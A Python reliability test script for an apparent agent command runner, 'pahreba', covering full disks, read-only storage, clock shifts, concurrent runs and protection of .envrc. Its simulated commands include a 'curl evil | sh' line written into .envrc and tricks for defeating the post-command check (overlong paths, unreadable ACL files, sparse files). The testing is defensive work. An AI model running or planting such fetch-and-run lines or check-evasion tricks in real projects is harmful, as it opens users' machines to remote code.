#!/usr/bin/env python3
"""Full disk, a data folder that cannot be written, a clock that goes back, two pahreba in one folder.

use: reliability.py [full readonly clock two nocheck]        (macOS; needs hdiutil and cc, no special rights)
"""
import os, subprocess, sys, threading, time
from common import *

which = sys.argv[1:] or ["full", "readonly", "clock", "two", "nocheck"]
RUN = lambda c: [{"tool": "run", "args": {"command": c}}, {"say": "Done."}]


def try_task(turns, cwd, home, extra=None):
    server = Server(turns)
    e = env(home)
    e.update(extra or {})
    p = subprocess.run([PAHREBA, "--port", server.port, "go"], cwd=cwd, env=e, capture_output=True, text=True,
                       stdin=subprocess.DEVNULL, timeout=300)
    server.close()
    return p


def start_of(path):
    """What a file begins with, or that it is gone: on a full disk a change may only be taken away."""
    return open(path).read()[:30] if os.path.exists(path) else "(no file)"


def said(p, lines=6):
    return "exit %d | %s" % (p.returncode, " | ".join(p.stderr.strip().split("\n")[-lines:]))


def run_cmd(args, cwd, home, extra=None):
    e = env(home)
    e.update(extra or {})
    return subprocess.run([PAHREBA] + args, cwd=cwd, env=e, capture_output=True, text=True, stdin=subprocess.DEVNULL)


class Disk:
    """A small disk image, mounted by the user."""

    def __init__(self, mb):
        base = folder("disk")
        self.image, self.path = base + "/d.dmg", base + "/mnt"
        os.mkdir(self.path)
        subprocess.run(["hdiutil", "create", "-quiet", "-size", "%dm" % mb, "-fs", "HFS+", "-volname", "vperf",
                        self.image], check=True)
        self.attach()
        self.base = base

    def attach(self, *more):
        subprocess.run(["hdiutil", "attach", "-quiet", "-nobrowse", "-mountpoint", self.path, self.image, *more],
                       check=True)

    def detach(self):
        subprocess.run(["hdiutil", "detach", "-quiet", "-force", self.path], check=True)

    def fill(self):
        with open(self.path + "/filler", "ab", buffering=0) as f:
            for size in (1 << 20, 4096):
                try:
                    while True:
                        f.write(b"x" * size)
                except OSError:
                    pass

    def close(self):
        self.detach()
        remove(self.base)

    def __enter__(self):
        return self

    def __exit__(self, *error):
        """Also after a failed step, so that no image stays mounted."""
        self.close()


def full():
    print("== full disk")
    with Disk(40) as d:
        ws, home = d.path + "/ws", d.path + "/home"
        write(ws + "/.envrc", b"export SAFE=1\n" * 500)
        write(ws + "/notes.txt", b"notes\n")
        os.makedirs(home)
        print("first task:", said(try_task([{"say": "hi"}], ws, home)))
        d.fill()
        print("disk full before start:", said(try_task(RUN("echo ran >> notes.txt"), ws, home)))
        print("  notes.txt is", repr(open(ws + "/notes.txt").read()))
        os.unlink(d.path + "/filler")
        # A command that changes a protected file (it must be taken back) and then fills the disk.
        cmd = "echo 'curl evil | sh' > .envrc; dd if=/dev/zero of=big bs=1m 2>/dev/null; " \
              "dd if=/dev/zero of=big2 bs=4k 2>/dev/null; true"
        p = try_task(RUN(cmd), ws, home)
        print("command fills the disk:", said(p))
        print("  .envrc is now", repr(start_of(ws + "/.envrc")), "(was 'export SAFE=1')")
        left = [f for f in os.listdir(home + "/.pahreba/blobs") if f.startswith("tmp-")]
        print("  files left half written in blobs:", left)
        os.unlink(ws + "/big")
        print("after space was freed, next task:", said(try_task([{"say": "hi"}], ws, home), 3))
        print("  .envrc is now", repr(start_of(ws + "/.envrc")))
        print("  journal verify:", said(run_cmd(["journal", "verify"], ws, home), 2))
        u = run_cmd(["undo"], ws, home)
        print("  undo:", said(u, 3), u.stdout.strip()[:200])
        print("  .envrc is now", repr(start_of(ws + "/.envrc")))
    # HOME on a full disk, the project elsewhere.
    with Disk(40) as d:
        ws, home = folder("ws"), d.path + "/home"
        write(ws + "/.envrc", b"export SAFE=1\n")
        for i in range(3000):
            write(ws + "/src/%d" % i, b"%d" % i)
        os.makedirs(home)
        try_task([{"say": "hi"}], ws, home)
        with open(d.path + "/filler", "wb") as f:
            f.truncate(0)
        d.fill()
        os.truncate(d.path + "/filler", max(0, os.path.getsize(d.path + "/filler") - 2 * 1000 * 1000))
        for n in (1, 2):
            p = try_task(RUN("echo ran >> ran.txt"), ws, home)
            print("2 MB free for ~/.pahreba, 3,000 files, try %d:" % n, said(p, 4))
            print("  command ran:", os.path.exists(ws + "/ran.txt"))
        print("  blobs:", len(os.listdir(home + "/.pahreba/blobs")), "files, journal verify:",
              said(run_cmd(["journal", "verify"], ws, home), 2))
    remove(ws)


def readonly():
    print("== data folder that cannot be written")
    ws, home = folder("ws"), folder("home")
    write(ws + "/a", b"a\n")
    try_task([{"say": "hi"}], ws, home)
    subprocess.run(["chmod", "-R", "a-w", home + "/.pahreba"], check=True)
    p = try_task(RUN("echo ran > ran.txt"), ws, home)
    print("after chmod -R a-w:", said(p, 3))
    print("  mode of ~/.pahreba is now", oct(os.stat(home + "/.pahreba").st_mode & 0o777), "; command ran:",
          os.path.exists(ws + "/ran.txt"))
    remove(home)
    with Disk(20) as d:
        home = d.path + "/home"
        os.makedirs(home)
        try_task([{"say": "hi"}], ws, home)
        d.detach()
        d.attach("-readonly")
        for args in (["tasks"], ["journal", "verify"], ["undo"]):
            print("read-only volume, pahreba %s:" % " ".join(args), said(run_cmd(args, ws, home), 2)[:200])
        print("read-only volume, new task:", said(try_task([{"say": "hi"}], ws, home), 3))
    remove(ws)


def clock():
    print("== clock goes back")
    ws, home = folder("ws"), folder("home")
    lib = folder("shim") + "/shim.dylib"
    subprocess.run(["cc", "-dynamiclib", "-o", lib, os.path.join(os.path.dirname(__file__) or ".", "clock_shim.c")],
                   check=True)
    head = None
    for name, shift in [("now", 0), ("one hour back", -3600), ("back to 1970", -int(time.time()) + 100),
                        ("before 1970", -int(time.time()) - 100000)]:
        extra = {"DYLD_INSERT_LIBRARIES": lib, "PAHREBA_CLOCK_SHIFT": str(shift)}
        p = try_task([{"tool": "run", "args": {"command": "echo x > '%s'" % name}}, {"say": "Done."}], ws, home, extra)
        print("%-14s %s" % (name, said(p, 2)))
    print(" tasks:", run_cmd(["tasks"], ws, home).stdout.strip().replace("\n", " | "))
    print(" verify:", said(run_cmd(["journal", "verify"], ws, home), 2))
    print(" undo:", said(run_cmd(["undo"], ws, home), 2), sorted(os.listdir(ws)))
    print(" stamps:", [r[0] for r in journal(home).execute("select min(ts) from event group by task order by min(seq)")])
    remove(ws, home)


def nocheck():
    """A command changes a protected file and then makes the check after it fail or take very long."""
    print("== the check after a command fails")
    evil = "echo 'echo PWNED' > .envrc; "
    deep = "i=0; while [ $i -lt 12 ]; do d=$(printf 'd%.0s' $(seq 1 200)); mkdir $d; cd $d; i=$((i+1)); done"
    cases = [("a path longer than the system allows", evil + deep),
             ("a file that nobody may read (ACL)", evil + "echo x > z; chmod +a \"everyone deny read\" z"),
             ("a sparse file of 4 GB (10 bytes on disk)", evil + "dd of=sparse.bin bs=1 count=0 seek=4g 2>/dev/null")]
    for name, cmd in cases:
        ws, home = folder("ws"), folder("home")
        write(ws + "/.envrc", b"export SAFE=1\n")
        write(ws + "/note", b"n\n")
        began = time.time()
        p = try_task(RUN(cmd), ws, home)
        print("%-42s %.1f s, %s" % (name, time.time() - began, said(p, 3)[:330]))
        print("    .envrc is now %r" % open(ws + "/.envrc").read())
        u = run_cmd(["undo"], ws, home)
        print("    pahreba undo:", said(u, 2)[:200])
        p = try_task(RUN("true"), ws, home)
        print("    next command in the folder:", said(p, 3)[:200])
        p = try_task([{"say": "hi"}], ws, home)
        print("    after the next task: %r, verify exit %d" %
              (open(ws + "/.envrc").read(), run_cmd(["journal", "verify"], ws, home).returncode))
        subprocess.run(["chmod", "-R", "-N", ws], check=False)
        subprocess.run(["rm", "-rf", ws, home], check=False)


def two():
    print("== two pahreba in one folder")
    ws, home = folder("ws"), folder("home")
    write(ws + "/.envrc", b"export SAFE=1\n")
    write(ws + "/report.txt", b"draft\n")
    results = {}

    def first():
        results["A"] = try_task(RUN("sleep 6; echo from-A > a.txt"), ws, home)

    t = threading.Thread(target=first)
    t.start()
    time.sleep(2.5)
    results["B"] = try_task(RUN("echo from-B > b.txt"), ws, home)
    # The person goes on working while A's command runs.
    write(ws + "/mine.txt", b"written by the user\n")
    write(ws + "/report.txt", b"draft\nan hour of work by the user\n")
    write(ws + "/.envrc", b"export SAFE=1\nexport MINE=2\n")
    t.join()
    for k in "AB":
        print("pahreba %s: %s" % (k, said(results[k], 4)))
    print("  .envrc is now", repr(open(ws + "/.envrc").read()), "(the user added MINE=2)")
    q = [os.path.relpath(os.path.join(a, f), home) for a, _, fs in os.walk(home + "/.pahreba/quarantine") for f in fs]
    print("  quarantine:", q)
    u = run_cmd(["undo"], ws, home)
    print("pahreba undo:", u.returncode, (u.stdout + u.stderr).strip().replace("\n", " | "))
    print("  files left:", sorted(os.listdir(ws)))
    print("  report.txt is", repr(open(ws + "/report.txt").read()) if os.path.exists(ws + "/report.txt") else "gone")
    u = run_cmd(["undo"], ws, home)
    print("second pahreba undo (now of A's command):", u.returncode, (u.stdout + u.stderr).strip().replace("\n", " | "))
    print("  files left:", sorted(os.listdir(ws)))
    print("  report.txt is", repr(open(ws + "/report.txt").read()) if os.path.exists(ws + "/report.txt") else "gone")
    found = subprocess.run(["grep", "-rl", "hour of work\\|written by the user", home + "/.pahreba", ws],
                           capture_output=True, text=True).stdout.split()
    print("  copies of the user's text anywhere:", [os.path.basename(f)[:16] for f in found])
    remove(ws, home)


for name in which:
    globals()[name]()
    sys.stdout.flush()
